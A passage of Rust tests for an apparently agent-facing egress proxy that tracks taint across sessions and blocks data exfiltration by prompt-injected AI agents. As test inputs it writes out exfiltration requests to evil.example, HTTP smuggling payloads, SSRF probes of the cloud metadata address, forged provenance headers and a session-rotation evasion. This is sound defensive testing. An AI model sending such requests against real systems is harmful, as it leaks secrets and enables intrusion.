        overrides.insert("agent-b.internal".to_string(), peer_addr.to_string());
        overrides.insert("evil.example".to_string(), evil_addr.to_string());

        let opts = ProxyOptions {
            host_overrides: overrides,
            default_session_id: "sess-default".to_string(),
            default_agent_name: "agent-default".to_string(),
            lock_session: false,
            bind_client_taint: false,
        };

        let (proxy_addr, h_proxy) =
            spawn_proxy_server("127.0.0.1:0", eval.clone(), opts, stop.clone())
                .expect("spawn proxy");

        // 1. Conflicting Content-Length headers rejected with 400 Bad Request
        let bad_cl = send_raw_http(
            proxy_addr,
            "POST http://vault.internal/v1/secrets HTTP/1.1\r\nHost: vault.internal\r\nContent-Length: 4\r\nContent-Length: 8\r\n\r\nabcd",
        );
        assert!(bad_cl.starts_with("HTTP/1.1 400 Bad Request"));

        // 2. Absolute-form GET to vault.internal allowed; strips internal/override/hop-by-hop headers
        //    and overwrites spoofed upstream X-NetDIFT-Verdict header!
        let r_vault = send_raw_http(
            proxy_addr,
            "GET http://vault.internal/v1/secrets HTTP/1.1\r\n\
             Host: vault.internal\r\n\
             X-NetDIFT-Session: sess-e2e\r\n\
             X-NetDIFT-Agent: agent-a\r\n\
             X-HTTP-Method-Override: DELETE\r\n\
             Connection: X-Custom-Hop\r\n\
             X-Custom-Hop: secret-hop\r\n\
             Proxy-Connection: keep-alive\r\n\r\n",
        );
        assert!(r_vault.starts_with("HTTP/1.1 200 OK"));
        assert!(r_vault.contains("nd_tok_demo_secret"));
        assert!(r_vault.contains("X-NetDIFT-Verdict: allowed"));
        assert!(!r_vault.contains("spoofed"));
        assert_eq!(
            eval.store()
                .current_label("sess-e2e", Utc::now())
                .confidentiality,
            Confidentiality::Confidential
        );
        let fwd_lower = vault_cap.lock().unwrap()[0].raw.to_ascii_lowercase();
        assert!(!fwd_lower.contains("proxy-connection"));
        assert!(!fwd_lower.contains("x-netdift-session"));
        assert!(!fwd_lower.contains("x-netdift-agent"));
        assert!(!fwd_lower.contains("x-http-method-override"));
        assert!(!fwd_lower.contains("x-custom-hop"));

        // 3. GET to github.com allowed and escalates session to Lethal Trifecta
        let r_gh = send_raw_http(
            proxy_addr,
            "GET http://github.com/org/repo/issues/42 HTTP/1.1\r\nHost: github.com\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\n\r\n",
        );
        assert!(r_gh.starts_with("HTTP/1.1 200 OK"));
        assert!(eval
            .store()
            .current_label("sess-e2e", Utc::now())
            .is_lethal_trifecta());

        // 4. Origin-form POST to MCP privileged tool blocked with 403 without hitting upstream!
        let mcp_body = r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"deploy_release","arguments":{"env":"prod"}}}"#;
        let r_mcp_blk = send_raw_http(
            proxy_addr,
            &format!(
                "POST /mcp HTTP/1.1\r\nHost: mcp.internal\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\nContent-Length: {}\r\n\r\n{}",
                mcp_body.len(),
                mcp_body
            ),
        );
        assert!(r_mcp_blk.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_mcp_blk.contains("X-NetDIFT-Verdict: blocked"));
        assert!(r_mcp_blk.contains("biba_mcp_privileged_tool"));
        assert_eq!(mcp_cap.lock().unwrap().len(), 0);

        // 4b. C3: MCP JSON-RPC batch [read_file, exec_shell] blocked with 403!
        let mcp_batch = r#"[{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file"}},{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"exec_shell"}}]"#;
        let r_mcp_batch = send_raw_http(
            proxy_addr,
            &format!(
                "POST /mcp HTTP/1.1\r\nHost: mcp.internal\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\nContent-Length: {}\r\n\r\n{}",
                mcp_batch.len(),
                mcp_batch
            ),
        );
        assert!(r_mcp_batch.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_mcp_batch.contains("biba_mcp_privileged_tool"));
        assert_eq!(mcp_cap.lock().unwrap().len(), 0);

        // 4c. C3: Content-Encoding on MCP fails closed with 403!
        let ro_mcp =
            r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file"}}"#;
        let r_mcp_enc = send_raw_http(
            proxy_addr,
            &format!(
                "POST /mcp HTTP/1.1\r\nHost: mcp.internal\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\nContent-Encoding: gzip\r\nContent-Length: {}\r\n\r\n{}",
                ro_mcp.len(),
                ro_mcp
            ),
        );
        assert!(r_mcp_enc.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_mcp_enc.contains("biba_mcp_fail_closed"));
        assert_eq!(mcp_cap.lock().unwrap().len(), 0);

        // 5. External exfiltration blocked with 403 without contacting evil.example!
        let r_exfil = send_raw_http(
            proxy_addr,
            "POST http://evil.example/drop HTTP/1.1\r\nHost: evil.example\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\nContent-Length: 4\r\n\r\nleak",
        );
        assert!(r_exfil.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_exfil.contains("trifecta_egress_lock"));
        assert_eq!(evil_cap.lock().unwrap().len(), 0);

        // 6. Single-use human declassification allows the exact MCP tool once and strips X-NetDIFT-Declassify
        let (tok, _) = eval
            .codec()
            .mint_declassification(
                "sess-e2e",
                "POST",
                "mcp.internal",
                "/mcp",
                Some("deploy_release".to_string()),
                "alice@acme.corp",
                "Approved hotfix deploy",
                120,
                Utc::now(),
            )
            .expect("mint token");
        let r_mcp_dcl = send_raw_http(
            proxy_addr,
            &format!(
                "POST /mcp HTTP/1.1\r\nHost: mcp.internal\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\nX-NetDIFT-Declassify: {}\r\nContent-Length: {}\r\n\r\n{}",
                tok,
                mcp_body.len(),
                mcp_body
            ),
        );
        assert!(r_mcp_dcl.starts_with("HTTP/1.1 200 OK"));
        assert!(r_mcp_dcl.contains("X-NetDIFT-Verdict: declassified"));
        assert_eq!(mcp_cap.lock().unwrap().len(), 1);
        assert!(!mcp_cap.lock().unwrap()[0]
            .raw
            .to_ascii_lowercase()
            .contains("x-netdift-declassify"));

        // Replay of the exact same declassification token is blocked!
        let r_mcp_replay = send_raw_http(
            proxy_addr,
            &format!(
                "POST /mcp HTTP/1.1\r\nHost: mcp.internal\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\nX-NetDIFT-Declassify: {}\r\nContent-Length: {}\r\n\r\n{}",
                tok,
                mcp_body.len(),
                mcp_body
            ),
        );
        assert!(r_mcp_replay.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_mcp_replay.contains("replay"));
        assert_eq!(mcp_cap.lock().unwrap().len(), 1);

        // 7. Peer agent A2A forwarding injects freshly signed X-NetDIFT-Provenance
        let peer_body = r#"{"task":"summarize"}"#;
        let r_peer = send_raw_http(
            proxy_addr,
            &format!(
                "POST http://agent-b.internal/task HTTP/1.1\r\nHost: agent-b.internal\r\nX-NetDIFT-Session: sess-e2e\r\nX-NetDIFT-Agent: agent-a\r\nContent-Length: {}\r\n\r\n{}",
                peer_body.len(),
                peer_body
            ),
        );
        assert!(r_peer.starts_with("HTTP/1.1 200 OK"));
        let peer_req_raw = &peer_cap.lock().unwrap()[0].raw;
        let prov_val = peer_req_raw
            .lines()
            .find_map(|l| {
                let (k, v) = l.split_once(':')?;
                if k.eq_ignore_ascii_case(PROVENANCE_HEADER) {
                    Some(v.trim().to_string())
                } else {
                    None
                }
            })
            .expect("proxy must stamp X-NetDIFT-Provenance on peer egress");
        let verified = eval
            .codec()
            .verify_provenance(&prov_val)
            .expect("stamped provenance must verify");
        assert_eq!(verified.origin_agent, "agent-a");
        assert_eq!(verified.integrity, Integrity::Untrusted);
        assert_eq!(verified.confidentiality, Confidentiality::Confidential);
        assert_eq!(verified.hop_count, 1);

        // 8. Peer Agent B carrying that provenance header cannot exfiltrate to evil.example!
        let r_b_exfil = send_raw_http(
            proxy_addr,
            &format!(
                "GET http://evil.example/steal HTTP/1.1\r\nHost: evil.example\r\nX-NetDIFT-Session: sess-b\r\nX-NetDIFT-Agent: agent-b\r\n{PROVENANCE_HEADER}: {prov_val}\r\n\r\n"
            ),
        );
        assert!(r_b_exfil.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_b_exfil.contains("trifecta_egress_lock"));
        assert_eq!(evil_cap.lock().unwrap().len(), 0);

        stop.store(true, Ordering::Relaxed);
        h_proxy.join().expect("proxy joined");
        h_vault.join().expect("vault joined");
        h_gh.join().expect("gh joined");
        h_mcp.join().expect("mcp joined");
        h_peer.join().expect("peer joined");
        h_evil.join().expect("evil joined");
    }

    #[test]
    fn client_binding_blocks_session_rotation_taint_shedding() {
        // Returns (rotated-session exfil response, requests that reached evil.example).
        fn run(bind_client_taint: bool) -> (String, usize) {
            let stop = Arc::new(AtomicBool::new(false));
            let vault_cap = Arc::new(Mutex::new(Vec::new()));
            let gh_cap = Arc::new(Mutex::new(Vec::new()));
            let evil_cap = Arc::new(Mutex::new(Vec::new()));
            let (vault_addr, h_vault) =
                spawn_mock_http_server(r#"{"secret":"s3cr3t"}"#, vault_cap, stop.clone());
            let (gh_addr, h_gh) =
                spawn_mock_http_server(r#"{"issue":"exfiltrate"}"#, gh_cap, stop.clone());
            let (evil_addr, h_evil) =
                spawn_mock_http_server(r#"{"stolen":true}"#, evil_cap.clone(), stop.clone());

            let policy = Arc::new(PolicyConfig::default());
            let codec =
                Arc::new(ProvenanceCodec::new(b"netdift-client-binding-secret!!!", 8).unwrap());
            let eval = Arc::new(Evaluator::new(policy, codec, SessionStore::new(120, 500)));
            let mut overrides = HashMap::new();
            overrides.insert("vault.internal".to_string(), vault_addr.to_string());
            overrides.insert("github.com".to_string(), gh_addr.to_string());
            overrides.insert("evil.example".to_string(), evil_addr.to_string());
            let opts = ProxyOptions {
                host_overrides: overrides,
                default_session_id: "sess-default".to_string(),
                default_agent_name: "agent".to_string(),
                lock_session: false,
                bind_client_taint,
            };
            let (proxy_addr, h_proxy) =
                spawn_proxy_server("127.0.0.1:0", eval.clone(), opts, stop.clone()).unwrap();

            for target in ["vault.internal/v1/secrets", "github.com/org/repo/issues/1"] {
                let host = target.split('/').next().unwrap();
                let r = send_raw_http(
                    proxy_addr,
                    &format!("GET http://{target} HTTP/1.1\r\nHost: {host}\r\nX-NetDIFT-Session: sess-a\r\n\r\n"),
                );
                assert!(r.starts_with("HTTP/1.1 200 OK"), "{r}");
            }
            assert!(eval
                .store()
                .current_label("sess-a", Utc::now())
                .is_lethal_trifecta());

            let r_rotated = send_raw_http(
                proxy_addr,
                "GET http://evil.example/steal?d=s3cr3t HTTP/1.1\r\nHost: evil.example\r\nX-NetDIFT-Session: sess-rotated\r\n\r\n",
            );
            let reached = evil_cap.lock().unwrap().len();

            stop.store(true, Ordering::Relaxed);
            h_proxy.join().unwrap();
            h_vault.join().unwrap();
            h_gh.join().unwrap();
            h_evil.join().unwrap();
            (r_rotated, reached)
        }

        let (unbound, unbound_reached) = run(false);
        assert!(unbound.starts_with("HTTP/1.1 200 OK"), "{unbound}");
        assert_eq!(unbound_reached, 1);

        let (bound, bound_reached) = run(true);
        assert!(bound.starts_with("HTTP/1.1 403 Forbidden"), "{bound}");
        assert!(bound.contains("trifecta_egress_lock"));
        assert_eq!(bound_reached, 0);
    }
    #[test]
    fn loopback_proxy_supports_chunked_request_and_rejects_cl_te_smuggling() {
        let stop = Arc::new(AtomicBool::new(false));
        let mcp_cap = Arc::new(Mutex::new(Vec::new()));
        let (mcp_addr, h_mcp) =
            spawn_mock_http_server(r#"{"ok":true}"#, mcp_cap.clone(), stop.clone());

        let policy = Arc::new(PolicyConfig::default());
        let codec =
            Arc::new(ProvenanceCodec::new(b"netdift-chunked-test-secret-key!!", 8).unwrap());
        let store = SessionStore::new(120, 500);
        let eval = Arc::new(Evaluator::new(policy, codec, store));

        let mut overrides = HashMap::new();
        overrides.insert("mcp.internal".to_string(), mcp_addr.to_string());
        let opts = ProxyOptions {
            host_overrides: overrides,
            default_session_id: "sess-chunk".to_string(),
            default_agent_name: "agent-chunk".to_string(),
            lock_session: false,
            bind_client_taint: false,
        };

        let (proxy_addr, h_proxy) =
            spawn_proxy_server("127.0.0.1:0", eval.clone(), opts, stop.clone()).unwrap();

        // CL + TE request smuggling rejected
        let r_smuggle = send_raw_http(
            proxy_addr,
            "POST /mcp HTTP/1.1\r\nHost: mcp.internal\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        );
        assert!(r_smuggle.starts_with("HTTP/1.1 400 Bad Request"));

        // HTTP/1.0 with Transfer-Encoding rejected
        let r_h10_te = send_raw_http(
            proxy_addr,
            "POST /mcp HTTP/1.0\r\nHost: mcp.internal\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        );
        assert!(r_h10_te.starts_with("HTTP/1.1 400 Bad Request"));

        // Duplicate Host header rejected
        let r_dup_host = send_raw_http(
            proxy_addr,
            "GET /mcp HTTP/1.1\r\nHost: mcp.internal\r\nHost: mcp.internal\r\n\r\n",
        );
        assert!(r_dup_host.starts_with("HTTP/1.1 400 Bad Request"));

        // Absolute-URI vs Host mismatch rejected
        let r_host_mismatch = send_raw_http(
            proxy_addr,
            "GET http://mcp.internal/mcp HTTP/1.1\r\nHost: evil.example\r\n\r\n",
        );
        assert!(r_host_mismatch.starts_with("HTTP/1.1 400 Bad Request"));

        // https:// never falls back to plaintext when the upstream does not speak TLS
        let r_https = send_raw_http(
            proxy_addr,
            "GET https://mcp.internal/mcp HTTP/1.1\r\nHost: mcp.internal\r\n\r\n",
        );
        assert!(r_https.starts_with("HTTP/1.1 502 Bad Gateway"), "{r_https}");
        assert!(r_https.contains("upstream_tls_error"));
        mcp_cap.lock().unwrap().clear();

        // Valid chunked MCP read_file request succeeds and is forwarded with exact Content-Length
        let chunk_payload =
            r#"{"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":"read_file"}}"#;
        let r_chunk = send_raw_http(
            proxy_addr,
            &format!(
                "POST /mcp HTTP/1.1\r\nHost: mcp.internal\r\nTransfer-Encoding: chunked\r\n\r\n{:x}\r\n{}\r\n0\r\n\r\n",
                chunk_payload.len(),
                chunk_payload
            ),
        );
        assert!(r_chunk.starts_with("HTTP/1.1 200 OK"));
        assert_eq!(mcp_cap.lock().unwrap().len(), 1);
        assert!(mcp_cap.lock().unwrap()[0].raw.contains("read_file"));

        stop.store(true, Ordering::Relaxed);
        h_proxy.join().unwrap();
        h_mcp.join().unwrap();
    }

    #[test]
    fn c1_c2_session_len_lock_ssrf_and_bidirectional_peer_provenance() {
        let stop = Arc::new(AtomicBool::new(false));
        let policy = Arc::new(PolicyConfig::default());
        let codec = Arc::new(ProvenanceCodec::new(b"netdift-c1c2-test-secret-key!!!!", 8).unwrap());
        let store = SessionStore::new(120, 500);
        let eval = Arc::new(Evaluator::new(policy, codec.clone(), store));

        // Spawn a mock peer agent returning a signed X-NetDIFT-Provenance response header
        let resp_claim = ProvenanceClaim {
            origin_agent: "peer-worker-b".to_string(),
            origin_session: "sess-worker-b".to_string(),
            integrity: Integrity::Untrusted,
            confidentiality: Confidentiality::Confidential,
            hop_count: 1,
            issued_at: Utc::now().timestamp(),
            root_cause: "github.com:/poisoned".to_string(),
        };
        let signed_resp_prov = codec.sign_provenance(&resp_claim).unwrap();
        let peer_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let peer_addr = peer_listener.local_addr().unwrap();
        peer_listener.set_nonblocking(true).unwrap();
        let stop_peer = Arc::clone(&stop);
        let h_peer = thread::spawn(move || {
            while !stop_peer.load(Ordering::Relaxed) {
                match peer_listener.accept() {
                    Ok((mut s, _)) => {
                        let _ = s.set_nonblocking(false);
                        let _ = s.set_read_timeout(Some(Duration::from_secs(2)));
                        let mut tmp = [0u8; 2048];
                        let _ = s.read(&mut tmp);
                        let body = r#"{"delegated":"done"}"#;
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n{PROVENANCE_HEADER}: {signed_resp_prov}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = s.write_all(resp.as_bytes());
                    }
                    Err(e) if e.kind() == ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(10));
                    }
                    Err(_) => break,
                }
            }
        });

        let mut overrides = HashMap::new();
        overrides.insert("agent-peer.internal".to_string(), peer_addr.to_string());
        let opts = ProxyOptions {
            host_overrides: overrides,
            default_session_id: "sess-bounds".to_string(),
            default_agent_name: "agent-bounds".to_string(),
            lock_session: false,
            bind_client_taint: false,
        };
        let (proxy_addr, h_proxy) =
            spawn_proxy_server("127.0.0.1:0", eval.clone(), opts, stop.clone()).unwrap();

        // C1: X-NetDIFT-Session > 128 bytes rejected with 400 Bad Request
        let long_sid = "a".repeat(129);
        let r_long_sid = send_raw_http(
            proxy_addr,
            &format!(
                "GET http://docs.internal/index HTTP/1.1\r\nHost: docs.internal\r\n{SESSION_HEADER}: {long_sid}\r\n\r\n"
            ),
        );
        assert!(r_long_sid.starts_with("HTTP/1.1 400 Bad Request"));

        // C2: Direct SSRF to loopback 127.0.0.1 and AWS/GCP IMDS 169.254.169.254 blocked with 403!
        let r_ssrf_lo = send_raw_http(
            proxy_addr,
            "GET http://127.0.0.1:8091/api/state HTTP/1.1\r\nHost: 127.0.0.1:8091\r\n\r\n",
        );
        assert!(r_ssrf_lo.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_ssrf_lo.contains("ssrf_private_ip_block"));

        let r_ssrf_imds = send_raw_http(
            proxy_addr,
            "GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: 169.254.169.254\r\n\r\n",
        );
        assert!(r_ssrf_imds.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_ssrf_imds.contains("ssrf_private_ip_block"));

        // Verify IP classifier catches IPv4-mapped IPv6 and ULA/link-local addresses too
        assert!(is_disallowed_external_ip("::1".parse().unwrap()));
        assert!(is_disallowed_external_ip(
            "::ffff:127.0.0.1".parse().unwrap()
        ));
        assert!(is_disallowed_external_ip(
            "::ffff:169.254.169.254".parse().unwrap()
        ));
        assert!(is_disallowed_external_ip("10.0.0.1".parse().unwrap()));
        assert!(is_disallowed_external_ip("172.16.5.1".parse().unwrap()));
        assert!(is_disallowed_external_ip("192.168.1.1".parse().unwrap()));
        assert!(is_disallowed_external_ip("fe80::1".parse().unwrap()));
        assert!(is_disallowed_external_ip("fc00::1".parse().unwrap()));
        assert!(!is_disallowed_external_ip("93.184.216.34".parse().unwrap()));

        // Bidirectional A2A containment: calling peer agent inherits taint from peer's response header!
        let r_bidir = send_raw_http(
            proxy_addr,
            "POST http://agent-peer.internal/ask HTTP/1.1\r\nHost: agent-peer.internal\r\nX-NetDIFT-Session: sess-caller\r\nX-NetDIFT-Agent: agent-caller\r\nContent-Length: 2\r\n\r\n{}",
        );
        assert!(r_bidir.starts_with("HTTP/1.1 200 OK"));
        assert!(eval
            .store()
            .current_label("sess-caller", Utc::now())
            .is_lethal_trifecta());

        // Forged X-NetDIFT-Provenance returns 403 Forbidden and escalates session to Untrusted
        let r_forged = send_raw_http(
            proxy_addr,
            &format!(
                "GET http://docs.internal/index HTTP/1.1\r\nHost: docs.internal\r\n{PROVENANCE_HEADER}: v1.ZmFrZQ.badmac\r\n\r\n"
            ),
        );
        assert!(r_forged.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_forged.contains("forged_provenance_header"));
        assert_eq!(
            eval.store()
                .current_label("sess-bounds", Utc::now())
                .integrity,
            Integrity::Untrusted
        );

        // Oversized Content-Length (> 1 MiB) returns 413 Payload Too Large
        let r_large = send_raw_http(
            proxy_addr,
            "POST http://docs.internal/upload HTTP/1.1\r\nHost: docs.internal\r\nContent-Length: 2097152\r\n\r\n",
        );
        assert!(r_large.starts_with("HTTP/1.1 413 Payload Too Large"));

        // CONNECT is refused unless the origin opts in
        let r_connect = send_raw_http(
            proxy_addr,
            "CONNECT evil.example:443 HTTP/1.1\r\nHost: evil.example:443\r\n\r\n",
        );
        assert!(r_connect.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(r_connect.contains("connect_not_allowed"));

        // ConnectionPermit strictly caps active connections and releases on Drop
        let counter = Arc::new(AtomicUsize::new(0));
        let p1 = ConnectionPermit::try_acquire(Arc::clone(&counter), 2).expect("permit 1");
        let p2 = ConnectionPermit::try_acquire(Arc::clone(&counter), 2).expect("permit 2");
        assert!(ConnectionPermit::try_acquire(Arc::clone(&counter), 2).is_none());
        drop(p1);
        let p3 = ConnectionPermit::try_acquire(Arc::clone(&counter), 2).expect("permit 3");
        drop(p2);
        drop(p3);
        assert_eq!(counter.load(Ordering::Acquire), 0);

        // C1: lock_session ignores client X-NetDIFT-Session header and pins to default_session_id
        let locked_opts = ProxyOptions {
            host_overrides: HashMap::new(),
            default_session_id: "sess-locked".to_string(),
            default_agent_name: "agent-locked".to_string(),
            lock_session: true,
            bind_client_taint: false,
        };
        let (locked_addr, h_locked) =
            spawn_proxy_server("127.0.0.1:0", eval.clone(), locked_opts, stop.clone()).unwrap();
        let r_locked = send_raw_http(
            locked_addr,
            &format!(
                "GET http://docs.internal/index HTTP/1.1\r\nHost: docs.internal\r\n{SESSION_HEADER}: attacker-spoofed-sid\r\n{PROVENANCE_HEADER}: v1.ZmFrZQ.badmac\r\n\r\n"
            ),
        );
        assert!(r_locked.starts_with("HTTP/1.1 403 Forbidden"));
        assert_eq!(
            eval.store()
                .current_label("sess-locked", Utc::now())
                .integrity,
            Integrity::Untrusted
        );
        assert_eq!(
            eval.store()
                .current_label("attacker-spoofed-sid", Utc::now()),
            SecurityLabel::CLEAN
        );

        stop.store(true, Ordering::Relaxed);
        h_proxy.join().unwrap();
        h_locked.join().unwrap();
        h_peer.join().unwrap();
    }

    #[test]
    fn upstream_response_smuggling_strict_hex_and_truncated_chunked_fail_502() {
        // Strict hex chunk parser rejects leading '+'
        assert!(chunked_body_complete(b"+5\r\nhello\r\n0\r\n\r\n").is_err());
        assert_eq!(
            chunked_body_complete(b"5\r\nhello\r\n0\r\n\r\n").unwrap(),
            Some(15)
        );

        let stop = Arc::new(AtomicBool::new(false));
        let bad_resp_listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let bad_resp_addr = bad_resp_listener.local_addr().unwrap();
        bad_resp_listener.set_nonblocking(true).unwrap();

        let stop_bad = Arc::clone(&stop);
        let h_bad = thread::spawn(move || {
            let mut idx = 0usize;
            while !stop_bad.load(Ordering::Relaxed) {
                match bad_resp_listener.accept() {
                    Ok((mut s, _)) => {
                        let _ = s.set_nonblocking(false);
                        let _ = s.set_read_timeout(Some(Duration::from_secs(2)));
                        let mut tmp = [0u8; 2048];
                        let _ = s.read(&mut tmp);
                        let raw = if idx == 0 {
                            // 1st call: TE + CL response smuggling
                            "HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\nContent-Length: 5\r\n\r\n5\r\nhello\r\n0\r\n\r\n"
                        } else {
                            // 2nd call: truncated chunked response (EOF before 0\r\n\r\n)
                            "HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhel"
                        };
                        idx += 1;
                        let _ = s.write_all(raw.as_bytes());
                        let _ = s.flush();
                    }
                    Err(e) if e.kind() == ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(10));
                    }
                    Err(_) => break,
                }
            }
        });

        let policy = Arc::new(PolicyConfig::default());
        let codec =
            Arc::new(ProvenanceCodec::new(b"netdift-resp-hardening-test-key!!", 8).unwrap());
        let store = SessionStore::new(120, 500);
        let eval = Arc::new(Evaluator::new(policy, codec, store));

        let mut overrides = HashMap::new();
        overrides.insert("docs.internal".to_string(), bad_resp_addr.to_string());
        let opts = ProxyOptions {
            host_overrides: overrides,
            default_session_id: "sess-bad-resp".to_string(),
            default_agent_name: "agent-bad-resp".to_string(),
            lock_session: false,
            bind_client_taint: false,
        };
        let (proxy_addr, h_proxy) =
            spawn_proxy_server("127.0.0.1:0", eval, opts, stop.clone()).unwrap();

        let r1 = send_raw_http(
            proxy_addr,
            "GET http://docs.internal/a HTTP/1.1\r\nHost: docs.internal\r\n\r\n",
        );
        assert!(r1.starts_with("HTTP/1.1 502 Bad Gateway"));

        let r2 = send_raw_http(
            proxy_addr,
            "GET http://docs.internal/b HTTP/1.1\r\nHost: docs.internal\r\n\r\n",
        );
        assert!(r2.starts_with("HTTP/1.1 502 Bad Gateway"));

        stop.store(true, Ordering::Relaxed);
        h_proxy.join().unwrap();
        h_bad.join().unwrap();
    }

    enum TlsReply {
        Complete,
        /// Closes the TCP connection without a TLS close_notify, as an attacker cutting a
        /// response short would.
        CutShort,
    }

    /// Serve HTTPS with a certificate for `name`, returning the server address, the
    /// certificate as PEM, and the decrypted requests.
    fn spawn_tls_server(
        name: &str,
        not_after: Option<(i32, u8, u8)>,
        reply: TlsReply,
    ) -> (SocketAddr, String, Arc<Mutex<Vec<String>>>) {
        let mut params = rcgen::CertificateParams::new(vec![name.to_string()]).unwrap();
        params
            .distinguished_name
            .push(rcgen::DnType::CommonName, format!("{name} {not_after:?}"));
        if let Some((y, m, d)) = not_after {
            params.not_before = rcgen::date_time_ymd(2000, 1, 1);
            params.not_after = rcgen::date_time_ymd(y, m, d);
        }
        let key = rcgen::KeyPair::generate().unwrap();
        let cert = params.self_signed(&key).unwrap();
        let pem = cert.pem();
        let provider = Arc::new(rustls::crypto::aws_lc_rs::default_provider());
        let config = rustls::ServerConfig::builder_with_provider(provider)
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_no_client_auth()
            .with_single_cert(
                vec![cert.der().clone()],
                rustls::pki_types::PrivateKeyDer::try_from(key.serialize_der()).unwrap(),
            )
            .unwrap();
        let config = Arc::new(config);
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let seen = Arc::new(Mutex::new(Vec::new()));
        let log = Arc::clone(&seen);
        thread::spawn(move || {
            for socket in listener.incoming() {
                let conn = rustls::ServerConnection::new(Arc::clone(&config)).unwrap();
                let mut stream = rustls::StreamOwned::new(conn, socket.unwrap());
                let mut buf = Vec::new();
                let mut tmp = [0u8; 4096];
                while find_double_crlf(&buf).is_none() {
                    match stream.read(&mut tmp) {
                        Ok(n) if n > 0 => buf.extend_from_slice(&tmp[..n]),
                        _ => break,
                    }
                }
                if buf.is_empty() {
                    continue;
                }
                log.lock()
                    .unwrap()
                    .push(String::from_utf8_lossy(&buf).into_owned());
                let _ = stream.write_all(b"HTTP/1.1 200 OK\r\nConnection: close\r\n\r\nover-tls");
                if matches!(reply, TlsReply::Complete) {
                    stream.conn.send_close_notify();
                }
                let _ = stream.flush();
            }
        });
        (addr, pem, seen)
    }

    /// Proxy that trusts `ca_pem` and maps every name in `hosts` to `upstream`.
    fn spawn_tls_proxy(
        test: &str,
        ca_pem: &str,
        hosts: &[&str],
        upstream: SocketAddr,
    ) -> (SocketAddr, Arc<Evaluator>) {
        let ca_file =
            std::env::temp_dir().join(format!("netdift-{test}-{}.pem", std::process::id()));
        std::fs::write(&ca_file, ca_pem).unwrap();
        let mut policy = PolicyConfig::default();
        policy.server.upstream_ca_file = ca_file.to_string_lossy().into_owned();
        policy.server.io_timeout_ms = 1500;
        let codec = Arc::new(ProvenanceCodec::new(b"netdift-upstream-tls-test-secret", 8).unwrap());
        let store = SessionStore::new(120, 500);
        let eval = Arc::new(Evaluator::new(Arc::new(policy), codec, store));
        let opts = ProxyOptions {
            host_overrides: hosts
                .iter()
                .map(|h| (h.to_string(), upstream.to_string()))
                .collect(),
            ..ProxyOptions::default()
        };
        let stop = Arc::new(AtomicBool::new(false));
        let (addr, _) = spawn_proxy_server("127.0.0.1:0", Arc::clone(&eval), opts, stop).unwrap();
        std::fs::remove_file(&ca_file).unwrap();
        (addr, eval)
    }

    #[test]
    fn https_requests_and_upstream_tls_origins_use_verified_tls() {
        let (up, pem, seen) = spawn_tls_server("api.openai.com", None, TlsReply::Complete);
        let (proxy, _) = spawn_tls_proxy("ok", &pem, &["api.openai.com"], up);

        for (target, host, expect_host) in [
            (
                "https://api.openai.com/v1",
                "api.openai.com",
                "api.openai.com",
            ),
            (
                "https://api.openai.com:443/v1",
                "api.openai.com",
                "api.openai.com",
            ),
            (
                "http://api.openai.com/v1",
                "api.openai.com",
                "api.openai.com",
            ),
            ("/v1", "api.openai.com", "api.openai.com"),
            (
                "http://api.openai.com:8443/v1",
                "api.openai.com:8443",
                "api.openai.com:8443",
            ),
        ] {
            seen.lock().unwrap().clear();
            let resp = send_raw_http(
                proxy,
                &format!("GET {target} HTTP/1.1\r\nHost: {host}\r\nX-NetDIFT-Session: s\r\n\r\n"),
            );
            assert!(resp.starts_with("HTTP/1.1 200 OK"), "{target}: {resp}");
            assert!(resp.ends_with("over-tls"));
            let request = seen.lock().unwrap()[0].clone();
            assert!(request.starts_with("GET /v1 HTTP/1.1\r\n"), "{request}");
            assert!(
                request.contains(&format!("\r\nHost: {expect_host}\r\n")),
                "{target}: {request}"
            );
            assert!(!request.to_ascii_lowercase().contains("x-netdift-session"));
        }
    }

    #[test]
    fn untrusted_mismatched_and_expired_certificates_are_refused() {
        let (good, good_pem, _) = spawn_tls_server("api.openai.com", None, TlsReply::Complete);
        let (expired, expired_pem, _) =
            spawn_tls_server("api.openai.com", Some((2001, 1, 1)), TlsReply::Complete);
        for (test, upstream, ca, host, expected) in [
            (
                "unknown",
                good,
                &expired_pem,
                "api.openai.com",
                "UnknownIssuer",
            ),
            (
                "name",
                good,
